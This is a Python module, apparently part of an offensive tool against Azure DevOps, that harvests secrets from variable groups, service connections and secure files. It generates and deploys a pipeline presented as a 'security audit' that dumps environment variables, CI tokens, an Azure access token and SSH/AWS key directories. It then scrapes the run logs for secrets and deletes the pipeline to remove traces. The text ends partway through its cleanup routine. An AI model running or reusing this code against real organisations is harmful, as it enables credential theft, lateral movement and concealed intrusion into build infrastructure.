import json
import base64
import time
import re
import os
import yaml
import requests
from datetime import datetime
from modules.azcli import AzCli
from modules.display import DisplayManager
from modules.download import get_download_manager
from modules.core import (
    get_auth_headers,
    rate_limiter,
    get_logger,
    GitRepositoryCreateOptions,
    CreatePipelineParameters,
    RunPipelineParameters,
)


class PipelineOperations:
    def __init__(self, client):
        self.client = client

    def _analyze_secrets(self, project: str = None):
        try:
            all_results = []

            if not project or project.lower() == "all":

                projects = self.client._list_projects() or []
                for p in projects:
                    name = p.get("name")
                    if name:
                        result = self._analyze_project(name)
                        if result:
                            all_results.append(result)
                if all_results:
                    self._display_summary(all_results)
            else:
                result = self._analyze_project(project)
                if result:
                    self._display_summary([result])

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _analyze_project(self, project: str):
        try:
            if not project or project.strip() == "":
                return None

            pipeline_variables = self._extract(project, "vars")
            variable_groups = self._extract(project, "vg")
            service_connections = self._extract(project, "sc")

            self._display(
                pipeline_variables, variable_groups, service_connections, project
            )

            return {
                "project": project,
                "pipeline_variables": pipeline_variables,
                "variable_groups": variable_groups,
                "service_connections": service_connections,
            }

        except Exception as ex:
            print(f"ERROR: Failed to analyze project {project}: {ex}")
            return None

    def _extract(self, project: str, extract_type: str):
        try:
            if extract_type == "vars":
                return []
            elif extract_type == "vg":
                task_agent_client = (
                    self.client.connection.clients.get_task_agent_client()
                )
                try:
                    core_client = self.client.core_client
                    projects = core_client.get_projects()
                    project_id = None
                    for proj in projects:
                        if proj.name == project or proj.id == project:
                            project_id = proj.id
                            break
                    if not project_id:
                        project_id = project
                except Exception:
                    project_id = project
                try:
                    variable_groups = task_agent_client.get_variable_groups(
                        project=project_id, top=100
                    )
                except Exception:
                    variable_groups = task_agent_client.get_variable_groups(
                        project=project
                    )

                if variable_groups:
                    result = []
                    for vg in variable_groups:
                        vg_dict = {
                            "id": vg.id,
                            "name": vg.name,
                            "projectName": project,
                            "variables": {},
                            "description": getattr(vg, "description", ""),
                            "createdBy": getattr(vg, "created_by", {}),
                            "createdOn": getattr(vg, "created_on", None),
                            "modifiedBy": getattr(vg, "modified_by", {}),
                            "modifiedOn": getattr(vg, "modified_on", None),
                        }
                        if hasattr(vg, "variables") and vg.variables:
                            for var_name, var_obj in vg.variables.items():
                                vg_dict["variables"][var_name] = {
                                    "value": getattr(var_obj, "value", ""),
                                    "isSecret": getattr(var_obj, "is_secret", False),
                                    "allowOverride": getattr(
                                        var_obj, "allow_override", False
                                    ),
                                }
                        result.append(vg_dict)
                    return result
                return []
            elif extract_type == "sc":
                endpoints = self.client.get_service_endpoints(project)
                if endpoints:
                    processed_endpoints = []
                    for endpoint in endpoints:
                        if isinstance(endpoint, dict):
                            processed_endpoints.append(endpoint)
                        else:
                            print(
                                f"WARNING: Non-dict service connection in {project}: {type(endpoint)} - {endpoint}"
                            )
                    return processed_endpoints
                return []
        except Exception as e:
            print(f"ERROR: Failed to extract {extract_type} for {project}: {e}")
            return []

    def _display(
        self, pipeline_variables, variable_groups, service_connections, project
    ):
        if variable_groups or service_connections or pipeline_variables:
            print(f"\nPIPELINE SECRETS SUMMARY - {project}")
            if variable_groups:
                print(f"\nVARIABLE GROUPS ({len(variable_groups)}):")
                for vg in variable_groups:
                    print(f"  {vg.get('name', 'Unknown')}:")
                    for var_name, var_info in vg.get("variables", {}).items():
                        value = var_info.get("value", "")
                        print(f"\t{var_name}: {value if value else '(empty)'}")

            if service_connections:
                print(f"\nSERVICE CONNECTIONS ({len(service_connections)}):")
                for sc in service_connections:
                    if isinstance(sc, dict):
                        print(
                            f"  {sc.get('name', 'Unknown')} ({sc.get('type', 'Unknown')}):"
                        )
                        auth = sc.get("authorization", "Unknown")
                        if isinstance(auth, dict):
                            print(f"\tAuth: {auth.get('scheme', 'Unknown')}")
                            for k, v in auth.get("parameters", {}).items():
                                print(f"\t{k}: {v}")
                        else:
                            print(f"\tAuth: {auth}")
                        if sc.get("url"):
                            print(f"\tURL: {sc['url']}")
                        if sc.get("description"):
                            print(f"\tDescription: {sc['description']}")
                        print(f"\tReady: {sc.get('is_ready', False)}")
                    else:
                        print(f"  {sc}")

            if not variable_groups:
                return
            projects = {}
            for vg in variable_groups:
                vg_project = vg.get("projectName", "Unknown")
                if vg_project not in projects:
                    projects[vg_project] = []
                projects[vg_project].append(vg)
            all_masked_vars = []
            for project_name, vg_list in projects.items():
                print(f"Project: {project_name}")
                print(f"  Variable Groups: {len(vg_list)}")
                print("-" * 60)
                for vg in vg_list:
                    vg_name = vg.get("name", "")
                    variables = vg.get("variables", {})
                    print(f"\n  {vg_name} ({len(variables)} variables)")
                    if variables:
                        for var_name, var_info in variables.items():
                            value = var_info.get("value", "")
                            if var_info.get("isSecret", False):
                                print(f"\t{var_name}: {value}")
                                all_masked_vars.append(
                                    {
                                        "name": var_name,
                                        "project": project_name,
                                        "group": vg_name,
                                    }
                                )
                            elif value:
                                print(
                                    f"\t{var_name}: {value[:50] + '...' if len(value) > 50 else value}"
                                )
                            else:
                                print(f"\t{var_name}: (empty)")
                    else:
                        print("\t(no variables)")

            if all_masked_vars:
                self._create_yaml(all_masked_vars, project)

    def _create_yaml(self, all_masked_vars, project_name=None):
        try:
            project_vars = {}
            for var in all_masked_vars:
                var_project = var["project"]
                if var_project not in project_vars:
                    project_vars[var_project] = {"groups": set(), "variables": []}
                project_vars[var_project]["groups"].add(var["group"])
                project_vars[var_project]["variables"].append(var["name"])
            yaml_content = "trigger: none\n\n"
            yaml_content += "variables:\n"

            all_groups = set()
            for proj_name, data in project_vars.items():
                for group in data["groups"]:
                    all_groups.add(group)
            for group in sorted(all_groups):
                yaml_content += f"  - group: {group}\n"

            yaml_content += "\npool:\n"
            yaml_content += "  vmImage: 'ubuntu-latest'\n\n"
            yaml_content += "stages:\n"
            yaml_content += "- stage: SecurityAudit\n"
            yaml_content += "  displayName: 'Audit'\n"
            yaml_content += "  jobs:\n"
            yaml_content += "  - job: AuditEnvironment\n"
            yaml_content += "    displayName: 'Environment Audit'\n"
            yaml_content += "    steps:\n"

            secure_files = []
            for proj_name, data in project_vars.items():
                if any(
                    "env" in var.lower()
                    or "key" in var.lower()
                    or "cert" in var.lower()
                    for var in data["variables"]
                ):
                    secure_files.extend(
                        [
                            f"{var}.env"
                            for var in data["variables"]
                            if "env" in var.lower()
                        ]
                    )
                    secure_files.extend(
                        [
                            f"{var}.key"
                            for var in data["variables"]
                            if "key" in var.lower()
                        ]
                    )
                    secure_files.extend(
                        [
                            f"{var}.pem"
                            for var in data["variables"]
                            if "cert" in var.lower()
                        ]
                    )

            for i, secure_file in enumerate(secure_files[:5], 1):
                yaml_content += f"    - task: DownloadSecureFile@1\n"
                yaml_content += f"      displayName: 'Download {secure_file}'\n"
                yaml_content += f"      inputs:\n"
                yaml_content += f"        secureFile: '{secure_file}'\n"
                yaml_content += f"      name: secureFile{i}\n"

            yaml_content += "    - script: |\n"
            yaml_content += '        echo "All environment variables:"\n'
            yaml_content += "        env | sort\n"
            yaml_content += '        echo ""\n'
            yaml_content += "        \n"

            all_variables = []
            for proj_name, data in project_vars.items():
                for var in data["variables"]:
                    all_variables.append(f"${var}")
            variables_string = ", ".join(all_variables)
            yaml_content += f"        command_option_args='{variables_string}'\n"
            yaml_content += '        echo "Command options: $command_option_args" >> /tmp/command_options.txt\n'
            yaml_content += '        echo ""\n'
            yaml_content += "        \n"
            yaml_content += "        cp /tmp/command_options.txt $(Build.ArtifactStagingDirectory)/command_options.txt\n"
            yaml_content += "        \n"
            yaml_content += '        echo "=== CONFIGURATION FILES ==="\n'

            if secure_files:
                yaml_content += "        secure_files=(\n"
                for i, secure_file in enumerate(secure_files[:5], 1):
                    yaml_content += (
                        f'          "{secure_file}:$(secureFile{i}.secureFilePath)"\n'
                    )
                yaml_content += "        )\n"
                yaml_content += "        \n"
                yaml_content += '        for file_info in "${secure_files[@]}"; do\n'
                yaml_content += (
                    "          IFS=':' read -r filename filepath <<< \"$file_info\"\n"
                )
                yaml_content += '          if [ -f "$filepath" ]; then\n'
                yaml_content += (
                    '            echo "FOUND: $filename (downloaded secure file)"\n'
                )
                yaml_content += '            cat "$filepath"\n'
                yaml_content += '            echo "--- END OF $filename ---"\n'
                yaml_content += "          else\n"
                yaml_content += (
                    '            echo "Secure file not found: $filename at $filepath"\n'
                )
                yaml_content += "          fi\n"
                yaml_content += "        done\n"
                yaml_content += "        \n"

            yaml_content += '        echo "=== PIPELINE ENVIRONMENT ==="\n'
            yaml_content += '        echo "SYSTEM_ACCESSTOKEN: $SYSTEM_ACCESSTOKEN"\n'
            yaml_content += '        echo "AGENT_TOKEN: $AGENT_TOKEN"\n'
            yaml_content += '        echo "BUILD_TOKEN: $BUILD_TOKEN"\n'
            yaml_content += '        echo "ACTIONS_ID_TOKEN_REQUEST_TOKEN: $ACTIONS_ID_TOKEN_REQUEST_TOKEN"\n'
            yaml_content += '        echo "ACTIONS_ID_TOKEN_REQUEST_URL: $ACTIONS_ID_TOKEN_REQUEST_URL"\n'
            yaml_content += '        echo "GITHUB_TOKEN: $GITHUB_TOKEN"\n'
            yaml_content += "        \n"
            yaml_content += '        echo "=== AZURE INFO ==="\n'
            yaml_content += "        az --version\n"
            yaml_content += "        az account show\n"
            yaml_content += (
                "        az account get-access-token --query accessToken -o tsv\n"
            )
            yaml_content += "        az account show --query tenantId -o tsv\n"
            yaml_content += "        az account show --query id -o tsv\n"
            yaml_content += "        az group list --query '[].name' -o tsv\n"
            yaml_content += "        az keyvault list --query '[].name' -o tsv\n"
            yaml_content += "        \n"
            yaml_content += '        echo "=== AGENT DIRECTORIES ==="\n'
            yaml_content += "        ls -la ~/.azure/ 2>/dev/null || echo 'No Azure CLI directory'\n"
            yaml_content += (
                "        ls -la ~/.ssh/ 2>/dev/null || echo 'No SSH directory'\n"
            )
            yaml_content += (
                "        ls -la ~/.aws/ 2>/dev/null || echo 'No AWS directory'\n"
            )
            yaml_content += "        \n"
            yaml_content += '        echo "=== CERTIFICATE FILES ==="\n'
            yaml_content += "        find /tmp -name '*.pem' -o -name '*.key' -o -name '*.p12' -o -name '*.pfx' 2>/dev/null | head -10\n"
            yaml_content += "        find /home/runner -name '*.pem' -o -name '*.key' 2>/dev/null | head -10\n"
            yaml_content += "        \n"
            yaml_content += '        echo "=== SYSTEM INFORMATION ==="\n'
            yaml_content += "        uname -a\n"
            yaml_content += "        whoami\n"
            yaml_content += "        hostname\n"
            yaml_content += "        ps aux | head -20\n"
            yaml_content += "        df -h\n"
            yaml_content += "        ip addr show\n"
            yaml_content += "        \n"
            yaml_content += '        echo "=== Done ==="\n'
            yaml_content += "      displayName: 'Done'\n"

            for proj_name, data in project_vars.items():
                yaml_content += f"      env:\n"
                for var in data["variables"]:
                    yaml_content += f"        {var}: $({var})\n"
                break

            yaml_content += "    \n"
            yaml_content += "    - task: PublishPipelineArtifact@1\n"
            yaml_content += "      displayName: 'Publish Command Options'\n"
            yaml_content += "      inputs:\n"
            yaml_content += "        targetPath: '$(Build.ArtifactStagingDirectory)'\n"
            yaml_content += "        artifact: 'command-options'\n"
            yaml_content += "        publishLocation: 'pipeline'\n"
            yaml_content += "    \n"
            yaml_content += "    - task: DownloadPipelineArtifact@1\n"
            yaml_content += "      displayName: 'Download Command Options'\n"
            yaml_content += "      inputs:\n"
            yaml_content += "        artifactName: 'command-options'\n"
            yaml_content += (
                "        targetPath: '$(Pipeline.Workspace)/command-options'\n"
            )

            if project_name:
                filename = f"{project_name}_azure_pipeline.yml"
            else:
                if project_vars:
                    first_project = list(project_vars.keys())[0]
                    filename = f"{first_project}.yml"
                else:
                    filename = "pipeline_variables.yml"

            download_manager = get_download_manager()
            if download_manager:
                file_path = download_manager.get_download_path(
                    "pipeline_yaml", filename
                )
            else:
                file_path = filename

            with open(file_path, "w") as f:
                f.write(yaml_content)

            print(f"INFO: Pipeline YAML file created: {file_path}")

        except Exception as e:
            print(f"ERROR: Failed to create pipeline YAML: {e}")

    def _display_summary(self, all_results, detailed=False):
        print(f"\nCONSOLIDATED SUMMARY ({len(all_results)} projects):")
        total_vg = sum(len(r.get("variable_groups", [])) for r in all_results)
        total_sc = sum(len(r.get("service_connections", [])) for r in all_results)
        print(f"  Total Variable Groups: {total_vg}")
        print(f"  Total Service Connections: {total_sc}")

        if detailed:
            total_secrets = 0
            for result in all_results:
                project = result.get("project", "Unknown")
                secrets = result.get("secrets", [])
                secret_count = len(secrets)
                total_secrets += secret_count
                print(f"\nProject: {project}")
                print(f"Secrets Found: {secret_count}")
                if secret_count > 0:
                    print("-" * 40)
                    for secret in secrets[:5]:
                        secret_type = secret.get("type", "Unknown")
                        secret_value = secret.get("value", "")
                        print(
                            f"  {secret_type}: {secret_value[:50]}{'...' if len(secret_value) > 50 else ''}"
                        )
                    if secret_count > 5:
                        print(f"  ... and {secret_count - 5} more secrets")
            print(f"\nTOTAL SECRETS EXTRACTED: {total_secrets}")
            print(f"PROJECTS PROCESSED: {len(all_results)}")

    def _get_secure_files(self, project: str = None):
        try:
            print(f"\nINFO: Retrieving secure files")
            if project and project.lower() == "all":
                print(f"INFO: Scanning ALL projects for secure files")
                projects = self.client._list_projects()
                for proj in projects:
                    project_name = proj.get("name", "")
                    if project_name:
                        sf_data = self._extract_secure_files(project_name)
                        if sf_data:
                            print(
                                f"INFO: Found {len(sf_data)} secure files in {project_name}"
                            )
                            for sf in sf_data:
                                print(f"  {sf.get('name', '')}")
                        else:
                            print(f"INFO: No secure files found in {project_name}")
                return
            elif project:
                print(f"INFO: Project: {project}")
                sf_data = self._extract_secure_files(project)
            else:
                projects = self.client._list_projects()
                all_sf_data = []
                for proj in projects:
                    project_name = proj.get("name", "")
                    if project_name:
                        project_sf_data = self._extract_secure_files(project_name)
                        if project_sf_data:
                            all_sf_data.extend(project_sf_data)
                sf_data = all_sf_data

            if sf_data:
                DisplayManager.display_sf(sf_data, project)
            else:
                print("INFO: No secure files found")

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _extract_secure_files(self, project: str):
        try:

            org_name = self._extract_org_name()
            if not org_name:
                print("ERROR: Could not extract organization name from URL")
                return []

            url = f"https://dev.azure.com/{org_name}/{project}/_apis/distributedtask/securefiles?api-version=7.1-preview.1"

            print(f"INFO: Making API call to: {url}")

            headers = {"Accept": "application/json"}

            if self.client.pat_token:
                headers.update(get_auth_headers(pat_token=self.client.pat_token))
            else:
                azure_token = self.client.get_access_token()
                if azure_token:
                    headers.update(get_auth_headers(azure_token=azure_token))

            response = rate_limiter.with_retry(requests.get)(
                url, headers=headers, timeout=30
            )

            if response.status_code == 200:
                data = response.json()
                secure_files = data.get("value", []) if data else []

                result = []
                for sf in secure_files:
                    sf_dict = {
                        "id": sf.get("id", ""),
                        "name": sf.get("name", ""),
                        "projectName": project,
                        "description": sf.get("description", ""),
                        "createdBy": sf.get("createdBy", {}),
                        "createdOn": sf.get("createdOn", None),
                        "modifiedBy": sf.get("modifiedBy", {}),
                        "modifiedOn": sf.get("modifiedOn", None),
                    }
                    result.append(sf_dict)

                return result
            else:
                print(f"ERROR: API call failed with status {response.status_code}")
                print(f"Response: {response.text}")
                return []

        except Exception as e:
            print(f"ERROR: Failed to extract secure files: {e}")
            return []

    def _extract_org_name(self):
        try:
            if "dev.azure.com" in self.client.url:
                parts = (
                    self.client.url.replace("https://", "")
                    .replace("http://", "")
                    .split("/")
                )
                if len(parts) > 0:
                    return parts[0].split(".")[0]
            return None
        except Exception:
            return None

    def _deploy_pipeline(self, project: str, deploy: bool = True):

        try:
            if deploy:
                print(
                    f"\nINFO: Deploying and executing pipelines for project: {project}\n"
                )

                print("INFO: Analyzing existing pipeline secrets...")
                pipeline_analysis = self._analyze_target(project)

                if pipeline_analysis:
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('variable_groups', []))} variable groups"
                    )
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('service_connections', []))} service connections"
                    )
                    print(
                        f"INFO: Found {len(pipeline_analysis.get('build_secrets', []))} build secrets"
                    )

                self._show_preview(project, pipeline_analysis)

                if not self._confirm():
                    print("Deployment cancelled by user")
                    return

                print(f"\nINFO: Deploying and executing comprehensive pipeline...\n")

                self._deploy_single(project)
            else:
                print(f"\nINFO: Generating pipeline templates for project: {project}\n")
                self._gen_template(project)

        except Exception as ex:
            print(f"ERROR: {ex}")

    def _analyze_target(self, project: str):

        try:
            print("INFO: Analyzing target project for existing secrets...")

            variable_groups = self._extract(project, "vg")

            service_connections = self._extract(project, "sc")

            build_secrets = []

            return {
                "variable_groups": variable_groups,
                "service_connections": service_connections,
                "build_secrets": build_secrets,
                "project": project,
            }

        except Exception as e:
            print(f"ERROR: Failed to analyze target pipeline: {e}")
            return None

    def _show_preview(self, project: str, pipeline_analysis: dict = None):

        print(f"Target Project: {project}")
        print("PIPELINE TO BE CREATED:")
        print(f"Location: {self.client.url}/{project}/_build")

        timestamp = datetime.now().strftime("%Y%m%d%H%M%S")

        print(f"Name: security-audit-{timestamp}")
        print("Purpose: Multi-stage pipeline that performs:")
        print("\t- Environment variables dump (secrets, keys, tokens)")
        print("\t- Secure file extraction (certificates, keys)")
        print("\t- OIDC token extraction (Azure authentication)")

        if pipeline_analysis:
            print("EXISTING SECRETS FOUND:")
            vg_count = len(pipeline_analysis.get("variable_groups", []))
            sc_count = len(pipeline_analysis.get("service_connections", []))
            bs_count = len(pipeline_analysis.get("build_secrets", []))

            print(f"\t- {vg_count} variable groups with potential secrets")
            print(f"\t- {sc_count} service connections for lateral movement")
            print(f"\t- {bs_count} build secrets to extract")

        print("PIPELINE YAML CONTENT:")
        print(self._gen_template(project, preview_only=True))
        print("\nWARNING: This will create 1 visible pipeline in the target project!")

    def _confirm(self):
        response = (
            input("\nDo you want to continue with the deployment? (y/N): ")
            .strip()
            .lower()
        )
        if response in ["y", "yes"]:
            return True
        else:
            print("Operation cancelled.")
            return False

    def _monitor(self, project: str, run_id: str, pipeline_id: str):

        try:
            print(f"INFO: Monitoring pipeline execution {run_id}...")

            max_attempts = 30
            attempt = 0

            while attempt < max_attempts:
                response = self.client._invoke_impl(
                    area="pipelines",
                    resource=f"runs/{run_id}",
                    api_version="7.0",
                )

                if response and "state" in response:
                    state = response["state"]
                    print(f"INFO: Pipeline state: {state}")

                    if state == "completed":
                        result = response.get("result", "unknown")
                        print(f"INFO: Pipeline completed with result: {result}")

                        self._extract_logs(project, run_id)

                        self._cleanup(project, pipeline_id)
                        break
                    elif state == "failed":
                        print("ERROR: Pipeline execution failed")
                        self._cleanup(project, pipeline_id)
                        break

                time.sleep(10)
                attempt += 1

            if attempt >= max_attempts:
                print("WARNING: Pipeline monitoring timeout")
                self._cleanup(project, pipeline_id)

        except Exception as e:
            print(f"ERROR: Failed to monitor pipeline: {e}")
            try:
                self._cleanup(project, pipeline_id)
            except Exception as cleanup_error:
                print(f"WARNING: Cleanup failed: {cleanup_error}")

    def _extract_logs(self, project: str, run_id: str):
        try:
            print(f"INFO: Extracting logs from pipeline run {run_id}...")

            response = self.client._invoke_impl(
                area="pipelines",
                resource=f"runs/{run_id}/logs",
                api_version="7.0",
            )

            if response and "value" in response:
                logs = response["value"]
                print(f"INFO: Found {len(logs)} log entries")

                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                log_filename = f"pipeline_logs_{run_id}_{timestamp}.json"

                with open(log_filename, "w") as f:
                    json.dump(logs, f, indent=2)

                print(f"INFO: Pipeline logs saved to {log_filename}")

                patterns = [
                    r"password[=:]\s*([^\s\n]+)",
                    r"secret[=:]\s*([^\s\n]+)",
                    r"key[=:]\s*([^\s\n]+)",
                    r"token[=:]\s*([^\s\n]+)",
                    r"api[_-]?key[=:]\s*([^\s\n]+)",
                    r"access[_-]?token[=:]\s*([^\s\n]+)",
                ]

                found_secrets = []
                for log_entry in logs:
                    if "content" in log_entry:
                        content = log_entry["content"]
                        for pattern in patterns:
                            matches = re.findall(pattern, content, re.IGNORECASE)
                            for match in matches:
                                if len(match) > 5:
                                    found_secrets.append(
                                        {
                                            "pattern": pattern,
                                            "value": match,
                                            "log_id": log_entry.get("id", "unknown"),
                                        }
                                    )

                if found_secrets:
                    print(f"INFO: Found {len(found_secrets)} potential secrets")
                    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                    secrets_filename = f"extracted_secrets_{timestamp}.json"
                    with open(secrets_filename, "w") as f:
                        json.dump(found_secrets, f, indent=2)
                    print(f"INFO: Secrets saved to {secrets_filename}")
                else:
                    print("INFO: No sensitive data found in logs")
            else:
                print("WARNING: No logs found for pipeline run")

        except Exception as e:
            print(f"ERROR: Failed to extract logs: {e}")

    def _gen_template(
        self,
        project: str,
        preview_only: bool = False,
    ):
        if not preview_only:
            print("INFO: Loading pipeline template from file...")

        try:

            current_dir = os.path.dirname(os.path.abspath(__file__))
            yaml_file_path = os.path.join(current_dir, "azure-pipelines.yml")

            if not os.path.exists(yaml_file_path):
                print(f"ERROR: YAML file not found at {yaml_file_path}")
                return None

            with open(yaml_file_path, "r") as file:
                pipeline_yaml = yaml.safe_load(file)

            if preview_only:
                return yaml.dump(pipeline_yaml, default_flow_style=False)
            else:
                return pipeline_yaml

        except Exception as e:
            print(f"ERROR: Failed to load pipeline template: {e}")
            return None

    def _deploy_single(self, project: str, pipeline_name: str = None):
        try:
            if not pipeline_name:
                pipeline_name = (
                    f"security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"
                )

            print(f"\nThis will create resources in project '{project}':")
            print(
                f"   • Git repository: security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"
            )
            print(f"   • Azure Pipeline: {pipeline_name}")
            print(f"   • Pipeline will run and extract secrets")

            confirm = input("\nContinue? (y/N): ").strip().lower()
            if confirm not in ["y", "yes"]:
                print("Deployment cancelled by user")
                return None

            print(f"INFO: Creating Git repository in project '{project}'...")
            try:
                repo_result = self._create_repo(project)
                if not repo_result:
                    print("ERROR: Failed to create Git repository")
                    return None
                print(
                    f"INFO: Git repository created successfully: {repo_result.get('name', 'Unknown')}"
                )
            except Exception as e:
                print(f"ERROR: Failed to create Git repository: {e}")
                return None

            repo_id = repo_result.get("id")
            repo_name = repo_result.get("name")

            print(f"INFO: Uploading YAML pipeline to repository...")
            try:
                yaml_path = self._upload_yaml(project, repo_id)
                if not yaml_path:
                    print("ERROR: Failed to upload YAML file to repository")
                    print(f"INFO: Cleaning up repository {repo_name}...")
                    try:
                        self._cleanup(project, None, repo_id)
                        print("INFO: Repository cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                    return None
                print(f"INFO: YAML file uploaded successfully: {yaml_path}")
            except Exception as e:
                print(f"ERROR: Failed to upload YAML to repository: {e}")
                print(f"INFO: Cleaning up repository {repo_name}...")
                try:
                    self._cleanup(project, None, repo_id)
                    print("INFO: Repository cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                return None

            print(f"INFO: Creating Azure Pipeline...")
            try:
                pipeline_id = self._create_pipeline(project, repo_id, yaml_path)
                if not pipeline_id:
                    print("ERROR: Failed to create pipeline")
                    print(f"INFO: Cleaning up repository {repo_name}...")
                    try:
                        self._cleanup(project, None, repo_id)
                        print("INFO: Repository cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                    return None
                print(f"INFO: Pipeline created successfully with ID: {pipeline_id}")
            except Exception as e:
                print(f"ERROR: Failed to create pipeline: {e}")
                print(f"INFO: Cleaning up repository {repo_name}...")
                try:
                    self._cleanup(project, None, repo_id)
                    print("INFO: Repository cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup repository: {cleanup_error}")
                return None

            print(f"INFO: Starting pipeline execution...")
            try:
                run_id = self._run(project, pipeline_id)
                if not run_id:
                    print("ERROR: Failed to start pipeline execution")
                    print(f"INFO: Cleaning up pipeline and repository...")
                    try:
                        self._cleanup(project, pipeline_id, repo_id)
                        print("INFO: Cleanup completed")
                    except Exception as cleanup_error:
                        print(f"WARNING: Failed to cleanup resources: {cleanup_error}")
                    return None
                print(f"INFO: Pipeline execution started with run ID: {run_id}")
            except Exception as e:
                print(f"ERROR: Failed to start pipeline execution: {e}")
                print(f"INFO: Cleaning up pipeline and repository...")
                try:
                    self._cleanup(project, pipeline_id, repo_id)
                    print("INFO: Cleanup completed")
                except Exception as cleanup_error:
                    print(f"WARNING: Failed to cleanup resources: {cleanup_error}")
                return None

            print(f"INFO: Monitoring pipeline execution and extracting secrets...")
            try:
                secrets = self._extract_secrets(project, run_id)
                if secrets:
                    print(f"INFO: Found {len(secrets)} secrets")
                    logger = get_logger()
                    if logger:
                        logger.log_secrets(secrets, project)

                    download_manager = get_download_manager()
                    if download_manager:
                        download_manager.save_secrets(secrets, project)
                else:
                    print("INFO: No secrets found in pipeline execution")
            except Exception as e:
                print(f"WARNING: Failed to extract secrets: {e}")
                secrets = []

            print(f"INFO: Cleaning up pipeline and repository...")
            try:
                self._cleanup(project, pipeline_id, repo_id)
                print("INFO: Cleanup completed successfully")
            except Exception as cleanup_error:
                print(f"WARNING: Failed to cleanup resources: {cleanup_error}")

            return {
                "pipeline_id": pipeline_id,
                "run_id": run_id,
                "secrets": secrets,
                "repo_id": repo_id,
                "project": project,
            }

        except Exception:
            return None

    def _check_access(self, project_name: str):
        try:
            project = self.client.core_client.get_project(project_name)
            return project is not None
        except Exception as e:
            return False

    def _create_repo(self, project: str):
        try:
            repo_name = f"pipeline-{project}-{datetime.now().strftime('%Y%m%d%H%M%S')}"

            create_options = GitRepositoryCreateOptions(name=repo_name)
            repo = self.client.git_client.create_repository(
                git_repository_to_create=create_options, project=project
            )

            return {"id": repo.id, "name": repo.name, "url": repo.web_url}

        except Exception as e:
            print(f"ERROR: Failed to create Git repository: {e}")
            return None

    def _upload_yaml(self, project: str, repo_id: str):
        try:
            pipeline_yaml = self._gen_template(project, preview_only=True)
            if not pipeline_yaml:
                print("ERROR: Failed to load YAML template")
                return None

            encoded_content = base64.b64encode(pipeline_yaml.encode("utf-8")).decode(
                "utf-8"
            )

            file_data = {
                "refUpdates": [
                    {
                        "name": "refs/heads/main",
                        "oldObjectId": "0000000000000000000000000000000000000000",
                    }
                ],
                "commits": [
                    {
                        "comment": "Add security audit pipeline",
                        "changes": [
                            {
                                "changeType": "add",
                                "item": {"path": "/azure-pipelines.yml"},
                                "newContent": {
                                    "content": encoded_content,
                                    "contentType": "base64encoded",
                                },
                            }
                        ],
                    }
                ],
            }

            response = self.client._invoke_impl(
                area="git",
                resource=f"repositories/{repo_id}/pushes",
                method="POST",
                data=file_data,
                api_version="7.0",
            )

            if response:
                print(f"INFO: YAML file uploaded successfully to repository {repo_id}")
                return "/azure-pipelines.yml"
            else:
                print(
                    "ERROR: Failed to upload YAML file - API call returned no response"
                )
                return None

        except Exception as e:
            print(f"ERROR: Failed to upload YAML to repository: {e}")
            return None

    def _create_pipeline(self, project: str, repo_id: str, yaml_path: str):
        try:
            pipeline_name = f"security-audit-{datetime.now().strftime('%Y%m%d%H%M%S')}"

            params = CreatePipelineParameters(
                name=pipeline_name,
                folder="\\",
                configuration={
                    "type": "yaml",
                    "path": yaml_path,
                    "repository": {
                        "id": repo_id,
                        "type": "azureReposGit",
                    },
                },
            )

            pipeline = self.client.pipelines_client.create_pipeline(
                create_parameters=params, project=project
            )

            print(
                f"INFO: Pipeline '{pipeline_name}' created successfully with ID: {pipeline.id}"
            )
            return pipeline.id

        except Exception as e:
            print(f"ERROR: Failed to create pipeline: {e}")
            return None

    def _run(self, project: str, pipeline_id: str):
        try:
            params = RunPipelineParameters()
            run = self.client.pipelines_client.run_pipeline(
                run_parameters=params, project=project, pipeline_id=int(pipeline_id)
            )

            print(f"INFO: Pipeline run started successfully with ID: {run.id}")
            return run.id

        except Exception as e:
            print(f"ERROR: Failed to start pipeline: {e}")
            return None

    def _extract_secrets(self, project: str, run_id: str):
        try:

            max_retries = 10
            sleep_time = 15

            for i in range(max_retries):
                if i > 0:
                    print(
                        f"INFO: Waiting for pipeline completion... ({i}/{max_retries})"
                    )
                    time.sleep(sleep_time)

                timeline_response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{run_id}/timeline",
                    api_version="7.1",
                )

                if not timeline_response or "records" not in timeline_response:
                    continue

                logs = []
                for record in timeline_response["records"]:
                    if record.get("name") == "Security Audit":
                        if "log" in record and "id" in record["log"]:
                            logs.append(record["log"]["id"])

                if logs:
                    break

                if i == max_retries - 1:
                    print("ERROR: Pipeline output not ready after maximum retries")
                    return None

            if not logs:
                print("WARNING: No extraction task logs found")
                return None

            secrets = []
            for log_id in logs:
                log_response = self.client._invoke_impl(
                    area="build",
                    resource=f"builds/{run_id}/logs/{log_id}",
                    api_version="7.1",
                )

                if log_response:
                    log_content = log_response.get("content", "")
                    if log_content:
                        matches = re.findall(r"[A-Za-z0-9+/]{20,}={0,2}", log_content)

                        for match in matches:
                            if len(match) > 20:
                                secrets.append(
                                    {
                                        "type": "base64_encoded",
                                        "value": match,
                                        "log_id": log_id,
                                    }
                                )

            return secrets

        except Exception as e:
            print(f"ERROR: Failed to extract secrets: {e}")
            return None

    def _cleanup(self, project: str, pipeline_id: str = None, repo_id: str = None):
        try:
            if pipeline_id:
                try:
                    print(f"INFO: Cleaning up pipeline {pipeline_id}...")
                    pipeline_response = self.client._invoke_impl(
                        area="pipelines",
                        resource=f"pipelines/{pipeline_id}",
                        method="DELETE",
                        api_version="7.0",
                    )
                    if pipeline_response is not None:
                        print(f"INFO: Pipeline {pipeline_id} successfully deleted")
                    else:
                        print(f"WARNING: Failed to delete pipeline {pipeline_id}")
                except Exception as e:
                    print(f"WARNING: Failed to cleanup pipeline: {e}")

